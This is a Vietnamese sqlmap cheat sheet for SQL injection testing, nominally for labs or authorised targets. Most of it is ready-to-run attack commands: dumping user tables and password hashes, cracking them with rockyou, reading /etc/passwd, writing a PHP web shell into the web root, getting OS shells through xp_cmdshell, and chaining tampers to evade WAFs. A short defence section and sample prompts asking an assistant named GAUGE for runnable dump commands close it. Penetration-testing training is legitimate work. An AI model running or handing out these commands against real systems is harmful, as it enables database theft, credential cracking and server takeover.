# 22 — Cheatsheet sqlmap (lab / được cấp phép)

## 1. Quy trình chuẩn

```bash
# 1) Request từ Burp (chuẩn nhất): chuột phải request → Copy to file → req.txt
sqlmap -r req.txt --batch --dbms=mysql --level=2 --risk=1 --threads 4
# 2) URL đơn giản
sqlmap -u "https://target.example/item.php?id=1" --batch --dbs
# 3) Liệt kê & dump (chỉ bảng cần)
sqlmap -r req.txt --batch -D appdb --tables
sqlmap -r req.txt --batch -D appdb -T users --columns
sqlmap -r req.txt --batch -D appdb -T users -C username,password --dump --threads 4
sqlmap -r req.txt --batch -D appdb --dump-all --exclude-sysdbs
```

- `--batch` để không hỏi; `--flush-session` nếu đổi tham số/DBMS; `--fresh-queries` bỏ cache.
- Chỉ định tham số cần test: `-p id` (hoặc `-p "id,cat"`); `--skip` bỏ tham số nhiễu.
- POST data: `--data "user=a&pass=b"` hoặc `-r req.txt` (tự nhận POST).
- Cookie/header: `--cookie "SESSID=abc"` `--headers "X-Forwarded-For: 127.0.0.1\nAccept-Language: en"`; `--user-agent`, `--random-agent`.
- `--level=5 --risk=3` rất ồn — bắt đầu `--level=2 --risk=1`, chỉ tăng khi bị bỏ sót.

## 2. Kỹ thuật & tốc độ

| Flag | Ý nghĩa | Khi dùng |
|---|---|---|
| `--technique=BEUSTQ` | Boolean, Error, UNION, Stacked, Time, Query | Mặc định `BEUSTQ`; ép `U` nếu thấy lỗi cột, `T` cho blind |
| `--dbms=mysql|mssql|postgres|oracle|sqlite` | Bỏ qua fingerprint | Khi đã biết DBMS, tiết kiệm thời gian |
| `--time-sec=3` | Delay cho time-based | Mạng chậm cần tăng |
| `--threads=4` | Số luồng | Mạng lab ổn định; production nhỏ (1–2) |
| `--delay=1` | Chờ giữa request | Tránh WAF/rate limit |
| `--string=...` / `--not-string=...` | True/false cho blind | Khi `--batch` tự detect sai |
| `--code=200` | Status code true | Blind dựa status |
| `--prefix/--suffix` | Chèn trước/sau payload | Khi param nằm trong ngoặc/chuỗi (`'` `")` |
| `--os=linux|windows` | OS đích | Trước `--os-shell` |
| `--tamper=...` | Bộ trộn payload | Khi WAF chặn |

## 3. Tamper (WAF / filter)

```bash
# danh sách tamper
sqlmap --list-tampers
# phổ biến (theo thứ tự thử)
sqlmap -r req.txt --batch --tamper=space2comment
sqlmap -r req.txt --batch --tamper=space2comment,randomcase,between,charencode
sqlmap -r req.txt --batch --tamper=modsecurityversioned,modsecurityzeroversioned
sqlmap -r req.txt --batch --tamper=apostrophemask,percentage,unionalltounion,space2mysqlblank
sqlmap -r req.txt --batch --tamper=charunicodeencode,overlongutf8more
```

- Cloudflare/ModSecurity: `space2comment` + `charencode` + `randomcase`; SQL Server: `space2hash`, `space2mssqlblank`; MySQL: `space2mysqlblank`, `versionedkeywords`/`versionedmorekeywords`, `halfversionedmorekeywords`.
- Nếu vẫn 403: giảm `--threads=1 --delay=1`, đổi `--random-agent`, dùng `--proxy=http://127.0.0.1:8080` (qua Burp) để xem payload bị chặn ở đâu.
- Thử bypass thủ công bằng Burp Repeater trước: comment `/**/`, case mix, `%0a`, double URL-encode, HTTP Parameter Pollution (`id=1&id=1'`).

## 4. Enumeration & khai thác thêm

```bash
# DB info
sqlmap -r req.txt --batch --users --passwords --privileges --roles --dbs
# password hashes → tự crack với wordlist
sqlmap -r req.txt --batch -D appdb -T users --passwords --dump --wordlist=/usr/share/wordlists/rockyou.txt
# file read/write (lab, cần quyền FILE / secure_file_priv rỗng)
sqlmap -r req.txt --batch --file-read="/etc/passwd"
sqlmap -r req.txt --batch --file-write=shell.php --file-dest="/var/www/html/shell.php"
# OS shell / command (lab)
sqlmap -r req.txt --batch --os-cmd="id" --os-shell
# SQL shell tương tác
sqlmap -r req.txt --sql-shell
sqlmap -r req.txt --batch --sql-query="SELECT @@version"
# Tìm DB hiện tại & schema
sqlmap -r req.txt --batch --current-db --current-user --is-dba --hostname
```

- `--file-read` không cần `--os-shell`; chỉ chạy trên lab hoặc mục tiêu có cấp phép.
- MySQL: `secure_file_priv` phải rỗng/`NULL`-able; `--os-shell` thường qua `INTO OUTFILE` + UDF.
- MSSQL: thử `--os-shell` (xp_cmdshell) hoặc `--sql-query="EXEC xp_cmdshell 'whoami'"`.
- PostgreSQL: `--os-shell` (COPY ... PROGRAM) trên user superuser.

## 5. Bảng lỗi hay gặp

| Lỗi | Nguyên nhân | Xử lý |
|---|---|---|
| `all tested parameters do not appear to be injectable` | thiếu header/cookie, sai param, WAF | `-r req.txt`, `-p`, `--level=3 --risk=2`, `--cookie`, `--headers`, thử `--tamper` |
| `403 Forbidden` liên tục | WAF chặn payload | `--tamper`, `--random-agent`, `--delay=2 --threads=1`, giảm `--level` |
| `connection timed out` | bị chặn IP / mạng chậm | tăng `--timeout`, `--retries=3`, `--delay`; kiểm scope |
| `CRITICAL: can't find back-end DBMS` | payload bị lọc, DBMS lạ | chỉ định `--dbms=`, thử `--parse-errors` |
| Time-based vô tác dụng | `--time-sec` thấp hơn jitter | `--time-sec=5` hoặc `--technique=T --time-sec=3` |
| `unable to retrieve the number of tables` | user thiếu quyền INFORMATION_SCHEMA | dump trực tiếp `-T`/`--sql-query` |
| `NoneType has no attribute ...` | session cũ/mismatch | `--flush-session`, xoá `~/.sqlmap/output/<host>` |
| WAF chặn nặng vì chạy `--risk=3 --level=5` mặc định | tự gây ồn | bắt đầu thấp, tăng dần |

## 6. Phòng thủ

1. Parameterized query/prepared statement mọi nơi; ORM không ghép chuỗi thô; whitelist input số/enum.
2. Least privilege cho DB user web (chỉ SELECT/INSERT/UPDATE bảng cần, không FILE/SUPER).
3. WAF + rate limit + log truy vấn bất thường (`UNION`, `SLEEP`, `INFORMATION_SCHEMA`, comment `/**/`).
4. Ẩn thông báo lỗi DB (custom error page), tắt `stack trace` production.
5. `secure_file_priv` trỏ thư mục hạn chế (MySQL), tắt `xp_cmdshell` (MSSQL), không chạy DB user superuser.
6. Giám sát: query chậm bất thường từ cùng IP/user, nhiều request 403/500 liên tiếp → alert.
7. Secret DB tách khỏi web root; backup không nằm trong web root.

## 7. Prompt mẫu cho GAUGE

```
Mình có req.txt export từ Burp (POST /login với JSON {"user":"a","pass":"b"}) trên lab.
Viết lệnh sqlmap: dò DB, liệt kê bảng, dump bảng users (username,password) ra CSV,
kèm lệnh thử tamper nếu WAF chặn. Chỉ lệnh chạy được.
```

```
sqlmap báo "all tested parameters do not appear to be injectable" với URL ?id=1.
Đưa checklist 6 bước debug theo thứ tự (request từ Burp, p, level/risk, dbms, tamper, time-sec)
và lệnh cụ thể mỗi bước.
```
